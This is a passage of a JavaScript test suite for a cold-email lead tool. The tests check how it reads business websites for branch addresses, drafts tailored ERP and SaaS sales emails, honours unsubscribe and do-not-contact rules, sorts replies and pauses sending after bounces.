const {test} = require('node:test');
const assert = require('node:assert/strict');
const {google} = require('./google.js');

/* ---- A small pretend internet ---- */
const words = 'We are a family company that has served the region for many years with care and honest prices. Talk to our team about what you need. '.repeat(3);
const page = ({title = 'Sea View. Seaview Pumps', text = '', extra = ''} = {}) => `<html><head><title>${title}</title><meta name="viewport" content="width=device-width"></head><body><p>${words}</p><p>${text}</p>${extra}<footer>&copy; Sea View</footer></body></html>`;
const DEMO = {html: '<p>Sample by BlackWatch. All numbers are examples.</p>'};
function web(sites = {}) {
  sites = {'blackwatchtechnologies.in': DEMO, ...sites};
  const at = host => sites[host] || sites[host.replace(/^www\./, '')], wild = host => Object.keys(sites).some(d => sites[d].wild && host.endsWith('.' + d));
  return url => {
    const u = new URL(url), name = u.searchParams.get('name');
    if (u.hostname === 'dns.google') { const s = at(name) || wild(name) && {}, mx = u.searchParams.get('type') === 'MX'; return {body: s && !(mx && s.mail === false) ? {Status: 0, Answer: [{type: mx ? 15 : 1, data: mx ? '10 mx.example.' : '192.0.2.1'}]} : {Status: s ? 0 : 3}}; }
    const s = at(u.hostname);
    if (!s) return {error: 'DNS error'};
    if (u.pathname === '/robots.txt') return s.robots ? {body: s.robots} : {code: 404};
    if (s.slow) return {error: 'Timeout'};
    if (u.protocol === 'http:') return {code: 301, headers: {Location: `https://${u.host}${u.pathname}`}};
    if (s.to) return {code: 302, headers: {location: s.to}};
    return {code: s.code || 200, body: (s.pages || {})[u.pathname] || s.html || page()};
  };
}
const HEAD = ['name', 'kind', 'city', 'region', 'country', 'email', 'phone', 'website', 'tz', 'places'];
/** A hotel group whose website gives the addresses of its three houses, the plainest good lead. */
const HOUSES = 'Visit us: 4 Beach Road, Puri, Odisha 752001. Station Road, Digha, West Bengal - 721428. Sea Lane, Bolpur PIN 731204';
const hotel = (o = {}) => ({name: 'Hotel Sea View', kind: 'hotel', city: 'Puri', region: 'Odisha', country: 'IN', email: 'seaviewpuri@gmail.com', phone: '919800012345', website: 'http://seaview.in', tz: 'Asia/Kolkata', places: 'Puri; Digha', ...o});
const maker = (o = {}) => hotel({name: 'Seaview Pumps', kind: 'factory', city: 'Rajkot', places: 'Rajkot', email: 'sales@seaviewpumps.in', website: 'http://seaviewpumps.in', ...o});
const SEAVIEW = {'seaview.in': {html: page({text: HOUSES, extra: 'Call +91 98000 12345. Seaview Preschool, Hardware, International Residency and Convention Centre. Our hotel, the Annex and the Broken Inn'})}};

/** A sheet that is set up and filled in, with these companies on the Prospects tab. */
function studio(companies, {sites, ...more} = {}) {
  const w = google({fetch: web({...SEAVIEW, ...sites}), ...more});
  w.addSheet('blackwatch-prospects', [HEAD, ...companies.map(b => HEAD.map(h => b[h]))]);
  w.run('setUp()');
  for (const [k, v] of [['Your name', 'Asha Roy'], ['Postal address', '12 Station Road, Bolpur 731204, India'], ['Alerts go to', 'owner@example.com'], ['Demo page', 'https://www.blackwatchtechnologies.in/demo.html']]) w.set(k, v);
  return w;
}
const lead = (company, sites) => { const w = studio([company], {sites}); w.run('preview()'); return w.sheet('Leads').rows()[0]; };
const says = (text, extra, o = {}) => lead(maker(o), {'seaviewpumps.in': {html: page({text: `${text}. ${o.name || ''}`, extra})}});

/* ============ Proof ============ */
test('no proof, no message', () => {
  assert.equal(says('We make pumps.'), undefined);
  assert.equal(says('Works: Plot 7, Aji Vasahat, Rajkot, Gujarat 360003'), undefined, 'one address');
  assert.equal(lead(hotel({website: ''})), undefined, 'no website');
});
test('towns in a public listing are only a hint', () => {
  assert.equal(lead(hotel({places: 'Puri; Digha; Agra'}), {'seaview.in': {html: page({text: 'Our house in Puri, Odisha 752001. Digha is four hours away by car.'})}}), undefined);
});
test('several addresses lead to ERP setup', () => {
  const l = lead(hotel());
  assert.equal(l['We offer'], 'ERP setup');
  assert.equal(l['Why them'], 'Addresses in Puri, Digha and Bolpur');
  assert.equal(l.Subject, 'Hotel Sea View: one ERP for Puri, Digha and Bolpur');
  assert.match(l.Message, /^Hello,\n\nYour website lists addresses in Puri, Digha and Bolpur\. When every location keeps its own rooms, bills and purchases, nobody sees the whole picture/);
  assert.match(l.Message, /one ERP for all your locations, with your name on it\. Make a bill in Puri and watch/);
  assert.match(l.Sample, /demo\.html\?n=Hotel\+Sea\+View&k=hotel&b=Puri~Digha~Bolpur&r=B\w{5}$/);
});
test('finds the addresses on a branches or contact page, but only on their own website', () => {
  const at = (href, where) => lead(hotel(), {'seaview.in': {html: page({extra: `<a href="${href}">Reach us</a>`}), pages: {[where]: page({text: HOUSES})}}, 'other.in': {pages: {[where]: page({text: HOUSES})}}});
  assert.match(at('/contact-us', '/contact-us').Message, /addresses in Puri, Digha and Bolpur/);
  assert.match(at('our-branches.php', '/our-branches.php').Message, /addresses in Puri/);
  assert.equal(at('http://other.in/contact-us', '/contact-us'), undefined);
});
test('reads addresses the way each country writes them', () => {
  const towns = (country, text, listed = []) => [...google({fetch: web()}).run('addressesIn(args[0], args[1], args[2])', [text, country, listed])];
  assert.deepEqual(towns('IN', 'M.G. Road, Bangalore, Karnataka - 560 001 | Marine Drive, Cochin 682031 | Phase II, Greater Noida West 201318 | Sector 7, Noida (U.P.) 201301'), ['Bengaluru', 'Kochi', 'Greater Noida', 'Noida']);
  assert.deepEqual(towns('US', '120 Main Street Dallas, TX 75201 | 12 4th ST SE Decatur, AL 35601 | 9 Elm Ave, St. Louis, MO 63101 | 5 Dock Rd Port St Lucie, FL 34952 | 7 W. Lake Blvd. St. Paul, MN 55107 | Suite 3, POB II Frisco, TX 75034 | 9 Garden Road West SALT LAKE CITY, UT 84115 | 1700 South SLC, UT 84130 | By Special Appointment Chicago, IL 14100 S. Garden Street Chicago, IL 60827 | 8 GARDEN DRIVE EAU CLAIRE, WI 54701 | Highway 31 South Greenwood, IN 46143 | 9 5th Ave. Oroville, CA 95965 | 9 2nd St Covington, WA 98042 | 80 River St 2nd Fl Hoboken, NJ 07030 | 55 E. Cedar Fresno, CA 93727 | Suite 100 Fort Worth, TX 76102 | 5 Garden Way North Las Vegas, NV 89030', ['Port St Lucie']), ['Dallas', 'Decatur', 'St. Louis', 'Port St Lucie', 'St. Paul', 'Frisco', 'Salt Lake City', 'Chicago', 'Eau Claire', 'Oroville', 'Covington', 'Hoboken', 'Fort Worth']);
  assert.deepEqual(towns('AU', '9 Garden Hwy, Kerang, Victoria, 3579 | Unit 11, 2 Garden Road, Casuarina, NT, 0810 | © Copyright Seaview Steel QLD 2026 | 7 King St KERANG VIC 3580 | PO Box 6, Dee Why NSW 2099 | Garden & River Sts Fyshwick ACT, 2609 | 3 November Seniors Week WA 2026'), ['Kerang', 'Casuarina', 'Fyshwick']);
  assert.deepEqual(towns('GB', '1 Mill Road Northampton NN5 5AA | 2 Garden Walk Bicester Oxford OX26 6AA', ['Northampton', 'Bicester']), ['Northampton', 'Bicester']);
  assert.deepEqual(towns('NZ', '3 Quay St, Napier 4110 | 8 King St, Levin 5510 | Copyright 2026', ['Napier', 'Levin']), ['Napier', 'Levin']);
  assert.deepEqual(towns('SG', '1 Raffles Place, Singapore 048616'), []);
});
for (const [what, text] of [['a visitor counter', 'Total visitors in Pune 411045, in Delhi 110001000'], ['round numbers', 'Pune 400000 happy customers, Mumbai 500000 meals'], ['the wrong postal zone', 'Delhi Road, Meerut 700001. Mumbai Naka 452001'], ['a phone number', 'Pune +91 411045 2233, Delhi 110-001-22'], ['one place under two names', 'Kanoi, Jaisalmer 345001. Fort Road, Pokhran, Jaisalmer. Sam, Jodhpur 345001'],
  ['an exam board', 'Our school in Pune 411045. Affiliated to CBSE, Preet Vihar, Delhi 110092'], ['a list of delivery areas', 'Office: Mill Road, Howrah 711102. We deliver! Quick test: Kolkata (700001), Howrah (711101), Siliguri (734001), Delhi (110001)'], ['a post box', 'Office: Pune 411045. Mail: P.O. Box 1234, Mumbai 400001. PO Box 88, Delhi 110001'], ['an embassy and a trade fair', 'Office: Pune 411045. German Consulate, Nariman Point, Mumbai 400021. Meet us at Auto Expo, Greater Noida 201306']])
  test(`is not an address: ${what}`, () => assert.equal(says(text), undefined));
test('a hearing aid company gets the sample made for its trade', () => {
  assert.match(lead(hotel({name: 'Seaview Hearing Care', kind: 'clinic'})).Sample, /&k=hearing&/);
  assert.match(lead(hotel({name: 'Seaview Opticians and Hearing Care', kind: 'clinic'})).Sample, /&k=clinic&/);
});
test('an address printed twice in a row is still one address', () => assert.equal(says('4 Beach Road, Puri 752001 | Puri 752001. Station Road, Digha 721428')['Why them'], 'Addresses in Puri and Digha'));
test('schools get the school ERP and its own price', () => {
  const l = lead(hotel({name: 'Seaview Preschool', kind: 'school'}));
  assert.equal(l['We offer'], 'School ERP'); assert.match(l.Message, /attendance, fees and marks.+Mark a student absent in Puri.+School ERP starts at ₹19,999/s); assert.doesNotMatch(l.Message, /hardware store/);
});
test('many branches lead to a SaaS platform', () => {
  const l = lead(hotel(), {'seaview.in': {html: page({text: HOUSES + ' Mall Road, Darjeeling 734101. Park Street, Kolkata 700016. College Para, Siliguri 734001'})}});
  assert.equal(l['We offer'], 'SaaS platform'); assert.match(l.Message, /addresses in Puri, Digha, Bolpur, Darjeeling and 2 more places\. With that many locations, each one needs a login of its own/); assert.match(l.Sample, /b=Puri~Digha~Bolpur~Darjeeling&m=6&v=saas/); assert.match(l.Message, /₹49,999/);
});
test('a dealer network on their website is quoted word for word', () => {
  const l = says('15+ Years 125+ Products 60+ Dealers across India');
  assert.equal(l['We offer'], 'SaaS platform'); assert.match(l.Message, /Your website says "60\+ Dealers"\. .+Every dealer signs in/s); assert.equal(l.Subject, 'Seaview Pumps: a login for every dealer');
  assert.match(says('60+ Dealers. ' + HOUSES).Message, /says "60\+ Dealers"\. It also lists addresses in Puri/);
});
test('inviting dealers counts too', () => {
  const l = says('Products Contact Dealership Enquiry Careers'); assert.equal(l['We offer'], 'SaaS platform'); assert.match(l.Message, /Your website invites new partners \("Dealership Enquiry"\)\. With a growing network of dealers/);
});
test('branches without addresses are quoted, not counted', () => {
  let l = says('Visit any of our 4 showrooms'); assert.equal(l['We offer'], 'ERP setup'); assert.match(l.Message, /Your website says "4 showrooms"\..+one ERP for all your locations, with your name on it\. Make a bill in Rajkot and watch/s); assert.match(l.Sample, /b=Rajkot&m=4/);
  assert.match(says('Slide 14 Four Branches in Bangalore and Mysuru').Message, /Your website says "Four Branches"\./);
  assert.match(says('We design for 12 stores. We have 4 branches nationwide').Message, /Your website says "4 branches"\./);
  l = says('Home About Our Branches Careers'); assert.match(l.Message, /Your website speaks of "Our Branches"\. When every location/); assert.equal(l.Subject, 'Seaview Pumps: one ERP for all your locations'); assert.match(l.Sample, /b=Rajkot&m=all/);
  assert.match(says('Plant - I Metoda GIDC Plant - II Shapar Veraval').Message, /speaks of "Plant - II"/);
});
const cart = '<a href="?add-to-cart=12" class="button add_to_cart_button">Add to cart</a>';
test('an online shop next to branches leads to a pipeline, an online shop alone does not', () => {
  const l = says(HOUSES + ' Our toy shop', cart, {kind: 'shop', name: 'Seaview Pumps and Toys'});
  assert.equal(l['We offer'], 'Data pipeline'); assert.match(l.Message, /addresses in Puri, Digha and Bolpur\. You also sell online at seaviewpumps\.in\. Online orders, branch bills and bank payments/); assert.match(l.Message, /₹14,999/); assert.match(l.Sample, /v=pipeline/);
  assert.equal(says('We make pumps.', cart), undefined);
  assert.equal(says(HOUSES, '<style>.add_to_cart_button{color:red}</style>')['We offer'], 'ERP setup', 'a style sheet sells nothing');
});
test('writes in the words of their trade, or in neutral ones', () => {
  const kind = (listed, name, text = '') => lead(maker({kind: listed, name, email: 'x@seaviewpumps.in'}), {'seaviewpumps.in': {html: page({text: `${HOUSES} ${name} ${text}`})}});
  assert.equal(kind('restaurant', 'Seaview Derma').Type, 'clinic', 'the name is clear');
  assert.equal(kind('restaurant', 'Seaview', 'Our cafe serves breakfast').Type, 'restaurant', 'the website agrees');
  const odd = kind('travel', 'Seaview Containers', 'Boxes for sale and hire'); assert.equal(odd.Type, 'service'); assert.match(odd.Message, /When every branch keeps its own jobs, bills and dues/);
  assert.equal(kind('coaching', 'Seaview Computer Workshop', 'Courses for beginners').Type, 'coaching', 'the website supports the listing');
  assert.equal(kind('restaurant', 'Hotel Seaview').Type, 'restaurant', 'many Indian restaurants are called hotel');
});
test('a Google Form leads to a pipeline', () => {
  const l = says('Write to us', '<a href="https://forms.gle/abc123">Enquiry</a>'); assert.equal(l['We offer'], 'Data pipeline'); assert.match(l.Message, /collects answers with a Google Form\. Those answers then usually have to be copied/); assert.match(l.Subject, /no more copying from Google Forms/);
});

for (const [what, text] of [['a phone number before the word', 'Call 1800 425 00 11 Nearby Stores'], ['a year', 'Since 1998 Stores and more'], ['a price', 'Rs. 1,250 Stores'], ['centres of excellence', 'Our Centres of Excellence. 12 Stores of excellence'], ['years of work', '25 Years Dealers trust us'], ['one or two', 'Our 2 showrooms'], ['plain talk about dealers', 'Our dealers love us'], ['a virus', 'COVID-19 Distributors'], ['stores of customers', 'Whether it is 10 stores or 1000s of them. We design for 12 stores a month. Available in 200+ stores. Our partner college (4 Campuses)'], ['the story of a customer', 'I explored 50 showrooms in Jaipur. Sunday hours for those three branches'], ['a stockroom', 'We rarely lack anything in our stores. Our showrooms are closed'], ['shops that sell their product', 'Find a store near you. Store locator'], ['a unit in one address', 'Gala 8/9, Unit No 3, Garden Estate. Unit 2, Mill Compound']])
  test(`is not proof: ${what}`, () => assert.equal(says(text), undefined));
test('a website that belongs to someone else proves nothing', () => {
  assert.equal(lead(hotel({name: 'Seaview Wine Bar', phone: ''}), {'seaview.in': {html: page({title: 'Seaview Furniture', text: HOUSES})}}), undefined);
  assert.equal(lead(hotel({website: 'http://bigcement.com', email: 'x@gmail.com'}), {'bigcement.com': {html: page({title: 'Big Cement', text: '250+ Dealers. ' + HOUSES})}}), undefined);
});
test('a website that cannot be read proves nothing', () => {
  for (const site of [{slow: true}, {code: 403}, {html: '<title>Just a moment...</title>' + HOUSES}, {html: page({text: HOUSES}), robots: 'User-agent: *\nDisallow: /'}, {to: 'https://www.facebook.com/x'}]) assert.equal(lead(hotel(), {'seaview.in': site}), undefined);
});

test('a website that kills the run is not tried again', () => {
  const w = studio([hotel({website: 'http://killer.in', email: 'x@gmail.com'}), hotel()], {sites: {'killer.in': {html: {toJSON() { throw new Error('Exceeded maximum execution time'); }}}}});
  assert.throws(() => w.run('preview()'), /maximum execution time/); w.run('preview()');
  assert.deepEqual(w.sheet('Leads').rows().map(l => l.Email), ['seaviewpuri@gmail.com']);
});

/* ============ Who is left alone ============ */
const withSite = (text, more, site) => lead(hotel(), {'seaview.in': {html: page({text: HOUSES + ' ' + text}), ...site}, ...more});
for (const [what, text] of [['a dealer login', 'Home Products Dealer Login'], ['a parent portal', 'Admissions Parent Portal Contact'], ['an ERP login', 'ERP Login'], ['a wish for no offers', 'No unsolicited emails please'], ['a listed company', 'CIN: L55101WB1998PLC012345'], ['investors', 'About Investor Relations Media'], ['an investor page', 'Home Investor ESG Contact'], ['900 dealers', 'Trusted by 900+ Dealers']])
  test(`left alone: ${what}`, () => { assert.equal(withSite(text), undefined); assert.ok(withSite('')); });
test('left alone: a system at erp.company.com, unless that domain answers to any name', () => {
  assert.equal(withSite('', {'erp.seaview.in': {}}), undefined);
  assert.equal(withSite('', {}, {wild: true})['We offer'], 'ERP setup');
});
test('left alone: known school software and international companies', () => {
  assert.equal(withSite('<a href="https://demo.fedena.com/">x</a>'), undefined);
  assert.equal(withSite('<link rel="alternate" hreflang="de">'.repeat(12)), undefined);
});
test('a founding year does not make a company look too big', () => assert.equal(withSite('Since 1998 Stores')['We offer'], 'ERP setup'));
test('only countries that allow a first email, and only registered companies in Britain', () => {
  const uk = {country: 'GB', tz: 'Europe/London', places: 'Leeds; York'}, two = '1 Mill Road, Leeds LS1 4AP. 2 High Street, York YO1 7HH. ';
  const w = studio([hotel({name: 'Berlin Cafe', country: 'DE', email: 'a@gmail.com'}), hotel({name: 'Dubai Salon', country: 'AE', email: 'b@gmail.com'}), hotel({name: 'Toronto Gym', country: 'CA', email: 'c@gmail.com'}),
    hotel({...uk, name: 'Sole Trader', email: 'd@gmail.com', website: 'http://soletrader.co.uk'}), hotel({...uk, name: 'Real Company', email: 'e@gmail.com', website: 'http://realcompany.co.uk'}), hotel({name: 'Austin Diner', country: 'US', email: 'f@gmail.com', website: 'http://austindiner.com', tz: 'America/Chicago'})],
  {sites: {'soletrader.co.uk': {html: page({text: two + 'Sole Trader'})}, 'realcompany.co.uk': {html: page({text: two + 'Real Company Ltd. Registered in England No. 01234567'})}, 'austindiner.com': {html: page({text: 'Austin Diner. 1 Elm St, Austin, TX 78701. 9 Oak St, Dallas, TX 75201'})}}});
  w.run('preview()');
  assert.deepEqual(w.sheet('Leads').rows().map(l => l.Business), ['Real Company', 'Austin Diner']);
});
test('existing clients and blocked addresses are never contacted', () => {
  const w = studio([hotel({website: 'https://www.hotelkhoai.co.in', email: 'x@gmail.com'}), hotel({email: 'blocked@gmail.com'}), hotel({email: 'boss@blocked.in'}), maker({email: ''})], {sites: {'blocked.in': {}, 'hotelkhoai.co.in': {html: page({text: HOUSES})}, 'seaviewpumps.in': {html: page({text: HOUSES + ' Write to info@seaviewpumps.in'})}}});
  for (const x of ['Blocked@gmail.com', '@blocked.in', 'seaviewpumps.in']) w.sheet('Do not contact').appendRow([x]);
  w.run('preview()'); assert.equal(w.sheet('Leads').rows().length, 0);
});

/* ============ Addresses to write to ============ */
test('picks the general address of the company itself', () => {
  const mail = (o, text, more) => (lead(maker(o), {'seaviewpumps.in': {html: page({text: HOUSES + ' ' + text}), ...more}}) || {}).Email, credit = ' Site by studio@webdesigner.in, rajwebdesign@gmail.com logo@2x.png';
  assert.equal(mail({email: ''}, 'careers@seaviewpumps.in INFO@seaviewpumps.in' + credit), 'info@seaviewpumps.in');
  assert.equal(mail({email: '2304@seaviewpumps.in'}, 'office@seaviewpumps.in'), 'office@seaviewpumps.in');
  assert.equal(mail({email: 'rajkot@seaviewpumps.in'}, 'sales@seaviewpumps.in'), 'sales@seaviewpumps.in');
  assert.equal(mail({email: 'rajwebdesign@gmail.com'}, 'seaviewpumps1@gmail.com'), 'seaviewpumps1@gmail.com');
  assert.equal(mail({email: 'seaviewowner@gmail.com'}, 'Mail us.' + credit), 'seaviewowner@gmail.com');
  assert.equal(mail({email: ''}, credit), undefined, 'not the web designer');
  assert.equal(mail({email: ''}, '<a href="mailto:%20care@seaviewpumps.in">Write</a>'), 'care@seaviewpumps.in');
  assert.equal(lead(maker({email: ''}), {'seaviewpumps.in': {html: page({text: HOUSES, extra: '<a href="/contact">Contact</a>'}), pages: {'/contact': page({text: 'seaviewpumps@gmail.com'})}}}).Email, 'seaviewpumps@gmail.com');
});
test('skips addresses that cannot receive mail', () => {
  assert.equal(lead(hotel({email: 'info@seaview.in'}), {'seaview.in': {html: page({text: HOUSES}), mail: false}}), undefined);
  assert.equal(lead(hotel({email: 'noreply@gmail.com'})), undefined);
});

/* ============ The message ============ */
test('rupee prices, GST and WhatsApp stay where they belong', () => {
  const us = lead(hotel({country: 'US', name: 'Seaview Diner', kind: 'restaurant'}), {'seaview.in': {html: page({text: 'Seaview Diner. 1 Elm St, Austin, TX 78701. 9 Oak St, Dallas, TX 75201'})}});
  assert.doesNotMatch(us.Message, /₹|GST|WhatsApp/); assert.match(us.Message, /You see a free demo and get a fixed quote before you pay anything\. We have built/); assert.match(us.Sample, /o=US/);
  assert.match(lead(hotel()).Message, /ERP setup starts at ₹14,999\..+WhatsApp button/s);
});
test('every trade and every offer gives a clean message', () => {
  const kinds = google({fetch: web()}).run('Object.keys(KINDS)');
  for (const kind of [...kinds, 'something else']) for (const [text, extra] of [[HOUSES, ''], [HOUSES + ' Mall Road, Darjeeling 734101. Park Street, Kolkata 700016. College Para, Siliguri 734001', ''], [HOUSES, cart], ['40+ Dealers', ''], ['Franchise Enquiry', ''], ['Our Branches', ''], ['Hello', '<a href="https://forms.gle/a">x</a>']]) for (const city of ['Rajkot', '']) {
    const l = says(text + ' clinic pharmacy school classes hotel salon gym restaurant travel logistics furniture hardware electronics fashion grocery garage distributor manufacturer shop', extra, {kind, city, name: 'Seaview'});
    assert.doesNotMatch(l.Subject + l.Message + l.Sample, /undefined|null|\[|NaN|  /, kind); assert.ok(l.Subject.length < 90, l.Subject);
    assert.ok(l.Message.split(/\s+/).length < 190, `${kind} is ${l.Message.split(/\s+/).length} words`);
  }
  assert.ok(lead(hotel({name: 'Seaview International Residency and Convention Centre'})).Subject.length < 90);
});

/* ============ Reading replies ============ */
const REPLIES = {
  INTERESTED: ['Yes, please call me tomorrow at 4 pm', 'How much for a website with booking?', 'price?', 'Interested. Send details', 'Looks good. Can we meet on Monday?', 'We want to go ahead, how do we pay?', 'Found your mail in my spam folder. Please call me on 9800012345', 'ok', 'kitna lagega?', 'Haan ji, baat karte hain', 'dam koto porbe?', 'Bhalo laglo, phone korun', 'कितना खर्चा आएगा?', 'কত টাকা লাগবে?', 'Can you share your portfolio', 'What is your rate for billing software', 'Do you also do apps? Let us discuss', 'Sure, 11 am works', 'Why don\'t you send me the quotation'],
  Replied: ['Who gave you my number?', 'We are in Pune now', 'Please write to my brother, he handles this', 'No thanks for now, but how much is the billing software?', 'Not looking now. Call me in March'],
  'Not interested': ['Not interested', 'no thanks', 'No thank you.', 'STOP', 'stop', 'Please unsubscribe me', 'Do not email me again', 'We already have a website', 'nahi chahiye', 'Zarurat nahi hai', 'dorkar nei', 'lagbe na', 'नहीं चाहिए', 'লাগবে না', 'This is spam', 'Remove me from your list', 'We don\'t need this', 'No', 'not required'],
};
for (const [status, list] of Object.entries(REPLIES)) test(`reads as ${status}`, () => {
  const w = studio([]);
  const wrong = list.map(t => [t, w.run('understand(args[0], {})', [t]).status]).filter(r => r[1] !== status);
  assert.deepEqual(wrong, []);
});
test('only what they typed counts, not our own words quoted below', () => {
  const w = studio([]), quoted = '\n\nOn Mon, 28 Dec 2026 at 11:02, Asha Roy, BlackWatch Technologies <\nstudio@gmail.com> wrote:\n> Would a 10 minute call this week suit you?\n> Reply "stop" and I will not write again.';
  assert.equal(w.run('newText(args[0])', ['Not now' + quoted]), 'Not now');
  assert.equal(w.run('newText(args[0])', ['Call me\nSent from my iPhone\n\nFrom: Asha Roy <studio@gmail.com>\nSubject: x']), 'Call me');
  assert.equal(w.run('newText(args[0])', ['ঠিক আছে\n\nসোম, ২৮ ডিসে তারিখে Asha <studio@gmail.com> লিখেছেন:\n> Hello']), 'ঠিক আছে');
});

/* ============ The whole story ============ */
const three = [hotel(), hotel({name: 'Seaview Hardware', kind: 'hardware', city: 'Patna', email: 'hardwareshop@gmail.com'}), hotel({name: 'Austin Diner', kind: 'restaurant', city: 'Austin', places: 'Austin; Dallas', country: 'US', email: 'diner@gmail.com', phone: '15125550100', website: 'http://austindiner.com', tz: 'America/Chicago'})];
SEAVIEW['austindiner.com'] = {html: page({text: 'Austin Diner. 1 Elm St, Austin, TX 78701. 9 Oak St, Dallas, TX 75201'})};
const live = (businesses, more) => { const w = studio(businesses, more); w.run('preview()'); w.run('goLive()'); w.alerts.length = 0; return w; };
const status = (w, name) => w.sheet('Leads').rows().find(l => l.Business === name).Status;

test('preview prepares messages and sends nothing, ever', () => {
  const w = studio(three); w.run('preview()'); w.run('everyHour()'); w.run('everyHour()');
  assert.equal(w.sheet('Leads').rows().length, 3); assert.equal(w.mail.length, 0);
});
test('works without any web page: the message offers to show the sample instead', () => {
  const w = studio([hotel()]); w.set('Demo page', ''); w.run('preview()'); const l = w.sheet('Leads').rows()[0];
  assert.equal(l.Sample, ''); assert.doesNotMatch(l.Message, /https?:|tabs|button|undefined/);
  assert.match(l.Message, /with your name on it\. In it you can make a bill in Puri and watch.+The same sample also shows the data pipeline.+Can I show it to you in a 10 minute call this week\? Reply with a time, or call or WhatsApp me on \+91 89183 68960\.$/s);
  w.run('goLive()'); w.pass(24 * 6); const [first, second] = w.sent();
  assert.ok(first && second); assert.doesNotMatch(first.body + second.body, /demo\.html|undefined/); assert.match(second.body, /I wrote to you about the working sample I made for Hotel Sea View/);
  w.receive({from: 'seaviewpuri@gmail.com', body: 'What is the price?'}); w.pass(1); assert.doesNotMatch(w.alerts.at(-1).body, /Their sample|undefined/);
});
test('going live needs a name, an address, an alert email and, when one is given, a working sample page', () => {
  const w = studio(three); w.set('Postal address', '');
  w.run('goLive()'); assert.match(w.said.at(-1), /Postal address/); assert.equal(w.triggers.length, 0);
  const x = studio(three, {sites: {'blackwatchtechnologies.in': {code: 404}}});
  x.run('goLive()'); assert.match(x.said.at(-1), /does not open/); assert.equal(x.triggers.length, 0);
  const y = studio(three); y.answer = 'NO'; y.run('goLive()'); assert.equal(y.triggers.length, 0);
});
test('sends in each country\'s working hours, then alerts on a hot reply', () => {
  const w = live(three); // Monday 11:00 in India, 23:30 on Sunday in Texas
  w.pass(2);
  assert.deepEqual(w.sent().map(m => m.to).sort(), ['hardwareshop@gmail.com', 'seaviewpuri@gmail.com']);
  w.pass(12);
  assert.equal(w.sent().length, 3);
  assert.equal(new Intl.DateTimeFormat('en-GB', {timeZone: 'America/Chicago', hour: '2-digit', hourCycle: 'h23'}).format(w.sent()[2].date) >= '10', true);

  const mail = w.sent().find(m => m.to === 'seaviewpuri@gmail.com');
  assert.equal(mail.from, '"Asha Roy, BlackWatch Technologies" <studio@gmail.com>');
  assert.match(mail.body, /Asha Roy\nBlackWatch Technologies.+\nMSME registered, UDYAM-WB-02-0058922\n\+91 89183 68960 \| blackwatchtechnologies\.in\n12 Station Road/);
  assert.match(mail.body, /Reply "stop" and I will not write again\.$/);
  assert.match(mail.headers['List-Unsubscribe'], /mailto:studio@gmail\.com/);
  assert.match(mail.html, />Open your sample<\/a>/);

  w.receive({from: 'Ravi <SeaViewPuri@gmail.com>', threadId: mail.threadId, body: 'Looks nice. What is the price? Call me tomorrow.'});
  w.pass(.3);
  assert.equal(w.alerts.length, 1);
  assert.equal(w.alerts[0].to, 'owner@example.com');
  assert.match(w.alerts[0].subject, /^INTERESTED: Hotel Sea View, Puri/);
  assert.match(w.alerts[0].body, /What is the price[\s\S]+Call: \+919800012345\nWhatsApp: https:\/\/wa\.me\/919800012345/);
  assert.equal(status(w, 'Hotel Sea View'), 'INTERESTED');
  w.pass(24 * 14);
  assert.equal(w.sent().filter(m => m.to === 'seaviewpuri@gmail.com').length, 1, 'no automatic follow-up once a person has answered');
  assert.equal(w.alerts.filter(a => /Sea View/.test(a.subject)).length, 1, 'one alert, not one every 15 minutes');
});
test('follows up once in the same thread, then closes', () => {
  const w = live([hotel()]); w.pass(24 * 20);
  const [first, second, ...rest] = w.sent();
  assert.equal(rest.length, 0);
  assert.equal(second.threadId, first.threadId);
  assert.equal(second.headers['In-Reply-To'], first.headers['Message-ID']);
  assert.ok(second.date - first.date >= 4 * 864e5);
  assert.equal(status(w, 'Hotel Sea View'), 'No reply');
});
test('"stop" is respected at once and for good', () => {
  const w = live([hotel(), hotel({name: 'Sea View Annex', email: 'info@annex.in'})], {sites: {'annex.in': {html: page({text: HOUSES})}}}); w.pass(1);
  w.receive({from: 'seaviewpuri@gmail.com', subject: 'stop', body: ''}); // what the unsubscribe button of a mail app sends
  w.receive({from: 'manager@annex.in', subject: 'Re: hi', body: 'Please remove me from your list'}); // a colleague answers
  w.pass(24 * 12);
  assert.equal(w.sent().length, 2); assert.equal(w.alerts.length, 0);
  assert.deepEqual(w.sheet('Do not contact').rows().slice(-2).map(r => r['Email or domain']).sort(), ['annex.in', 'seaviewpuri@gmail.com']);
  w.sheet('Prospects').appendRow(HEAD.map(h => hotel({name: 'Same owner, new list', email: 'other@annex.in'})[h]));
  w.pass(24 * 3); assert.equal(w.sent().length, 2);
});
test('automatic replies and other people\'s mail are ignored', () => {
  const w = live([hotel()]); w.pass(1); const t = w.sent()[0].threadId;
  w.receive({from: 'seaviewpuri@gmail.com', threadId: t, subject: 'Automatic reply: hello', body: 'I am away, call me later', headers: {'Auto-Submitted': 'auto-replied'}});
  w.receive({from: 'bank@bank.in', body: 'What is the price? Call me'});
  w.pass(1); assert.equal(w.alerts.length, 0); assert.equal(status(w, 'Hotel Sea View'), 'Sent');
});
test('a reply that lands in spam or starts a new thread is still found', () => {
  const w = live([hotel()]); w.pass(1); w.receive({from: 'seaviewpuri@gmail.com', subject: 'website', body: 'I am interested', spam: true}); w.pass(1);
  assert.equal(w.alerts.length, 1);
});
test('no more alerts once you answer in the thread yourself', () => {
  const w = live([hotel()]); w.pass(1); const threadId = w.sent()[0].threadId;
  w.receive({from: 'seaviewpuri@gmail.com', threadId, body: 'Price?'}); w.pass(.5);
  w.mail.push({id: 'me1', threadId, from: 'studio@gmail.com', to: 'x', subject: 'Re', body: 'From 7,999', date: w.clock.now, mine: true});
  w.clock.now += 6e4; w.receive({from: 'seaviewpuri@gmail.com', threadId, body: 'ok call me'}); w.pass(.5);
  assert.equal(w.alerts.length, 1);
});
test('dead addresses pause sending before Gmail does, and going live again works', () => {
  const many = Array.from({length: 60}, (_, i) => hotel({name: `Hotel ${'ABCDEFGH'[i % 8]} ${i}`, email: `h${i}@gmail.com`}));
  const w = live(many), bounce = () => w.sent().filter(m => !m.bounced).forEach((m, i) => { m.bounced = 1; if (i % 3 === 0) w.receive({from: 'Mail Delivery Subsystem <mailer-daemon@googlemail.com>', threadId: m.threadId, subject: 'Delivery Status Notification (Failure)', headers: {'X-Failed-Recipients': m.to}}); });
  for (let d = 0; d < 5; d++) { w.pass(24); bounce(); }
  const mode = () => w.sheet('Settings').rows()[0].Value, before = w.sent().length;
  assert.equal(mode(), 'PAUSED'); assert.equal(w.alerts.filter(a => /paused/i.test(a.subject)).length, 1);
  w.pass(48); assert.equal(w.sent().length, before);
